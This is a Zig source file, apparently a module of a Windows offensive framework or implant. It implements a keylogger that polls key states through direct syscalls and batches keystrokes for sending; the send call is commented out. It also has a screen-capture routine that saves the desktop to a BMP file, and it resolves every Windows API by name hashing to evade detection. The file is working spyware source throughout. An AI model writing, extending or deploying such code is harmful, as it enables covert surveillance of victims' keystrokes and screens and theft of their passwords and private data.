const std = @import("std");
const root = @import("../root.zig");
const syscalls = root.core.syscalls;
const dbg = root.common.dbg;
const windows = root.common.windows;

// Constants for Screen Capture
const SRCCOPY: u32 = 0x00CC0020;
const BI_RGB: u32 = 0;
const DIB_RGB_COLORS: u32 = 0;

pub fn startKeylogger(allocator: std.mem.Allocator, duration_secs: u32) !void {
    var buffer = std.ArrayList(u8).empty;
    defer buffer.deinit(allocator);

    const start_time = root.api.resolver.resolveAPI(root.api.resolver.H_KERNEL32, root.api.resolver.additiveHash("GetTickCount64"));
    const pGetTickCount64: *const fn () callconv(root.common.WINAPI) u64 = @ptrCast(start_time orelse return error.MissingAPI);
    
    const start_tick = pGetTickCount64();
    const duration_ms = @as(u64, duration_secs) * 1000;

    var last_state = [_]usize{0} ** 256;

    while (pGetTickCount64() - start_tick < duration_ms) {
        var i: i32 = 8; // Skip mouse buttons
        while (i < 256) : (i += 1) {
            const state = syscalls.NtUserGetAsyncKeyState(i);
            const is_pressed = (state & 0x8000) != 0;
            
            if (is_pressed and last_state[@as(usize, @intCast(i))] == 0) {
                // Key just pressed
                try buffer.append(allocator, @as(u8, @intCast(i))); // Simplistic mapping for PoC
                dbg("Key pressed: {d}", .{i});
            }
            last_state[@as(usize, @intCast(i))] = if (is_pressed) 1 else 0;
        }

        if (buffer.items.len >= 50) {
            dbg("Batch reached. Sending {d} keys.", .{buffer.items.len});
            // network.send(buffer.items);
            buffer.clearRetainingCapacity();
        }
        
        // Sleep to prevent high CPU
        const pSleep: *const fn (u32) callconv(root.common.WINAPI) void = @ptrCast(root.api.resolver.resolveAPI(root.api.resolver.H_KERNEL32, root.api.resolver.additiveHash("Sleep")) orelse return error.MissingAPI);
        pSleep(10);
    }
}

pub fn takeScreenshot() !void {
    dbg("Initiating Screen Capture...", .{});

    // 1. Resolve APIs
    const hUser32 = root.api.resolver.H_USER32;
    const hGdi32 = root.api.resolver.H_GDI32;
    const hKernel32 = root.api.resolver.H_KERNEL32;

    const pGetDesktopWindow: *const fn () callconv(root.common.WINAPI) windows.HWND = @ptrCast(root.api.resolver.resolveAPI(hUser32, root.api.resolver.additiveHash("GetDesktopWindow")) orelse return error.MissingAPI);
    const pGetWindowDC: *const fn (?windows.HWND) callconv(root.common.WINAPI) ?root.common.HDC = @ptrCast(root.api.resolver.resolveAPI(hUser32, root.api.resolver.additiveHash("GetWindowDC")) orelse return error.MissingAPI);
    const pGetSystemMetrics: *const fn (i32) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hUser32, root.api.resolver.additiveHash("GetSystemMetrics")) orelse return error.MissingAPI);
    const pReleaseDC: *const fn (?windows.HWND, root.common.HDC) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hUser32, root.api.resolver.additiveHash("ReleaseDC")) orelse return error.MissingAPI);

    const pCreateCompatibleDC: *const fn (?root.common.HDC) callconv(root.common.WINAPI) ?root.common.HDC = @ptrCast(root.api.resolver.resolveAPI(hGdi32, root.api.resolver.additiveHash("CreateCompatibleDC")) orelse return error.MissingAPI);
    const pCreateCompatibleBitmap: *const fn (root.common.HDC, i32, i32) callconv(root.common.WINAPI) ?root.common.HBITMAP = @ptrCast(root.api.resolver.resolveAPI(hGdi32, root.api.resolver.additiveHash("CreateCompatibleBitmap")) orelse return error.MissingAPI);
    const pSelectObject: *const fn (root.common.HDC, root.common.HGDIOBJ) callconv(root.common.WINAPI) ?root.common.HGDIOBJ = @ptrCast(root.api.resolver.resolveAPI(hGdi32, root.api.resolver.additiveHash("SelectObject")) orelse return error.MissingAPI);
    const pBitBlt: *const fn (root.common.HDC, i32, i32, i32, i32, root.common.HDC, i32, i32, u32) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hGdi32, root.api.resolver.additiveHash("BitBlt")) orelse return error.MissingAPI);
    const pGetDIBits: *const fn (root.common.HDC, root.common.HBITMAP, u32, u32, ?*anyopaque, *root.api.defs.BITMAPINFO, u32) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hGdi32, root.api.resolver.additiveHash("GetDIBits")) orelse return error.MissingAPI);
    const pDeleteDC: *const fn (root.common.HDC) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hGdi32, root.api.resolver.additiveHash("DeleteDC")) orelse return error.MissingAPI);
    const pDeleteObject: *const fn (root.common.HGDIOBJ) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hGdi32, root.api.resolver.additiveHash("DeleteObject")) orelse return error.MissingAPI);

    const pCreateFileW: *const fn ([*:0]const u16, u32, u32, ?*anyopaque, u32, u32, ?windows.HANDLE) callconv(root.common.WINAPI) windows.HANDLE = @ptrCast(root.api.resolver.resolveAPI(hKernel32, root.api.resolver.additiveHash("CreateFileW")) orelse return error.MissingAPI);
    const pWriteFile: *const fn (windows.HANDLE, ?*const anyopaque, u32, ?*u32, ?*anyopaque) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hKernel32, root.api.resolver.additiveHash("WriteFile")) orelse return error.MissingAPI);
    const pCloseHandle: *const fn (windows.HANDLE) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hKernel32, root.api.resolver.additiveHash("CloseHandle")) orelse return error.MissingAPI);
    const pHeapAlloc: *const fn (windows.HANDLE, u32, usize) callconv(root.common.WINAPI) ?*anyopaque = @ptrCast(root.api.resolver.resolveAPI(hKernel32, root.api.resolver.additiveHash("HeapAlloc")) orelse return error.MissingAPI);
    const pHeapFree: *const fn (windows.HANDLE, u32, ?*anyopaque) callconv(root.common.WINAPI) i32 = @ptrCast(root.api.resolver.resolveAPI(hKernel32, root.api.resolver.additiveHash("HeapFree")) orelse return error.MissingAPI);
    const pGetProcessHeap: *const fn () callconv(root.common.WINAPI) windows.HANDLE = @ptrCast(root.api.resolver.resolveAPI(hKernel32, root.api.resolver.additiveHash("GetProcessHeap")) orelse return error.MissingAPI);

    // 2. Capture Screen
    const hDesktop = pGetDesktopWindow();
    const hdcScreen = pGetWindowDC(hDesktop) orelse return error.CaptureFailed;
    defer _ = pReleaseDC(hDesktop, hdcScreen);

    const nWidth = pGetSystemMetrics(0); // SM_CXSCREEN
    const nHeight = pGetSystemMetrics(1); // SM_CYSCREEN

    const hdcMemDC = pCreateCompatibleDC(hdcScreen) orelse return error.CaptureFailed;
    defer _ = pDeleteDC(hdcMemDC);

    const hbmScreen = pCreateCompatibleBitmap(hdcScreen, nWidth, nHeight) orelse return error.CaptureFailed;
    defer _ = pDeleteObject(hbmScreen);
    
    _ = pSelectObject(hdcMemDC, hbmScreen);
    _ = pBitBlt(hdcMemDC, 0, 0, nWidth, nHeight, hdcScreen, 0, 0, SRCCOPY);

    // 3. Prepare Bitmap Headers
    var bmi: root.api.defs.BITMAPINFO = undefined;
    @memset(std.mem.asBytes(&bmi), 0);
    bmi.bmiHeader.biSize = @sizeOf(root.api.defs.BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = nWidth;
    bmi.bmiHeader.biHeight = nHeight;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 24;
    bmi.bmiHeader.biCompression = BI_RGB;

    const scanline_bits = nWidth * 24 + 31;
    const aligned_scanline = @divTrunc(scanline_bits, 32) * 4;
    const dwBmpSize = @as(usize, @intCast(aligned_scanline)) * @as(usize, @intCast(nHeight));
    
    const hHeap = pGetProcessHeap();
    const pPixels = pHeapAlloc(hHeap, 0, dwBmpSize) orelse return error.OutOfMemory;
    defer _ = pHeapFree(hHeap, 0, pPixels);

    _ = pGetDIBits(hdcMemDC, hbmScreen, 0, @intCast(nHeight), pPixels, &bmi, DIB_RGB_COLORS);

    // Manually serialize BITMAPFILEHEADER (14 bytes) to avoid any struct padding issues
    var bfh_bytes: [14]u8 = undefined;
    bfh_bytes[0] = 'B';
    bfh_bytes[1] = 'M';
    
    const file_size = 54 + @as(u32, @intCast(dwBmpSize));
    std.mem.writeInt(u32, bfh_bytes[2..6], file_size, .little);
    
    bfh_bytes[6] = 0; // reserved1
    bfh_bytes[7] = 0;
    bfh_bytes[8] = 0; // reserved2
    bfh_bytes[9] = 0;
    
    std.mem.writeInt(u32, bfh_bytes[10..14], 54, .little); // bfOffBits

    // 4. Save to File
    const filename = std.unicode.utf8ToUtf16LeStringLiteral("screenshot.bmp");
    const hFile = pCreateFileW(filename, 0x40000000, 1, null, 2, 128, null); // GENERIC_WRITE, FILE_SHARE_READ, CREATE_ALWAYS
    if (@intFromPtr(hFile) == @as(usize, 0xFFFFFFFFFFFFFFFF)) return error.FileAccessDenied;
    defer _ = pCloseHandle(hFile);

    _ = pWriteFile(hFile, &bfh_bytes, 14, null, null);
    _ = pWriteFile(hFile, &bmi.bmiHeader, @sizeOf(root.api.defs.BITMAPINFOHEADER), null, null);
    _ = pWriteFile(hFile, pPixels, @as(u32, @intCast(dwBmpSize)), null, null);

    dbg("Screen Capture saved to screenshot.bmp", .{});
}
